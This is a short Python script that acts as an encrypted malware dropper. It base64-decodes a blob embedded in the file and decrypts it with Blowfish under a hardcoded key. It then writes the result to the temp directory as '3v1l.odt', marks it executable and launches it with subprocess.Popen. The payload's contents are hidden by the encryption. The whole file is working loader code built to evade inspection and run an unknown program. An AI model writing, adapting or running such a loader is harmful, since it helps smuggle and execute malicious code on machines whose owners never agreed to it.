
import base64
from Crypto.Cipher import Blowfish
from Crypto.Util.Padding import unpad
import os
import sys
import tempfile
import subprocess
import shlex

key = b'DefaultBlowfishKey123'
extension = 'odt'

def main():
    encoded = """F8gO+mCMFJMDJWg4WY9DJKERIsIAEPVyPoIgpkIMjauwsos2ram8JxZ2CwaYC4H7w8VvQcwVQUTzIqAiMtducGb8fkxDAOBBK6TSKF5j8WejmNabfSnH/ry/5D26C5sZwEGMExFzNp4v2OJJklBaWBwOk5XwKLuyHne0yt46E8yFv8epXT3QiFPgSkaGlwfHpj7Py8yfLBnpLGSWZ7HgAvMu5DHwvPHQ7Swujixk3WFc8Us6it3O6p8lDslD+8X0FpdgiKvAxBcYX6bEkyvHv3UqIf5JgppgsCIzuj2iAac7vWeaiiuL1FdcmKPsTYklDTfYqI17Z4yDYumCywG1Epf7XjKzeFNCqfSngQ/cqybwPm7EJFT5ElAIgBTTBLqzVAuQof+MZPDuJ64k/PvlUnzFC8sRq/obL8S/yx2d8IEIA9902ybR2z5KHwE23TzMlQKCJKm/29yfLunk1TlCgmBL7G7MZ7c+IGvB38XlA/I1/HGff6vv6rcaSQkA7ZOTbOocrXe0ekez6mvMcPpTH3uwC+X62Ek1VITr+WMiIzOuyZG6dVQRxPw9zJJwjJWcLiNL6TzNneM5O7++Fa+i308QfhSsJGWOhL9tkWXp6Zm6ePAP2CjDOAq81r8qEGuZob5fShDL4AcrmJ+ggsoq6FfqTIYgnVhZpgBugXiXVUHOSFutdkIsCYgLkd1YaRa0jf2N7TGWX1xxsIKOexQKo9KbSo0Rbckwr9qIgZdJuT8JDdMiclj80w45R9GURLJPXPg0zqT+ymFoQnr1jl6+/IhiNuDHjZ8cCEqhnvaQOAHg5qp1jhQlD1FYy549jAscWx7mSkFOjFGm/4e+5JCKz3q37srrGWuxi11NxncJ15plkOqLURYEUxKpuprwMm60+tSgKQYo7GuCmdOMIjTE2ohRvPyuPY+FGgJJzPBsuKaP8pAImkGpooiOsubT+5Ao6tSwZL+zDaE93YmZ+cET6eM3FZWCl1YLBhkZyxUf7RUtHUmUqqvPsTVe0gioXJTfk9eV5e9XjEpar4GFzXhc4nAakvtttpHaJ4wxERazMcDZpaNb60XwNw=="""
    encrypted = base64.b64decode(encoded)
    iv = encrypted[:8]
    ct = encrypted[8:]

    cipher = Blowfish.new(key, Blowfish.MODE_CBC, iv)
    decrypted = unpad(cipher.decrypt(ct), Blowfish.block_size)

    # Write the unencrypted payload to a temporary file
    temp_dir = tempfile.gettempdir()
    temp_file_name = f"3v1l.{extension}"
    temp_file_path = ""

    try:
        temp_file_path = os.path.join(temp_dir, temp_file_name)

        with open(temp_file_path, 'wb') as f:
            f.write(decrypted)

        # Make the file executable on Linux/macOS
        if os.name == 'posix':
            os.chmod(temp_file_path, 0o755)

        # Execute the temporary file using a more robust method
        print(f"[*] Executing {temp_file_path}")

        # Popen is used to avoid blocking the script and to handle various file types
        subprocess.Popen([temp_file_path])

    except OSError as e:
        print(f"[!] Error executing file: {e}")
    finally:
        # The temporary file is not deleted here to allow it to be executed
        pass

def run():
    main()

if __name__ == "__main__":
    main()
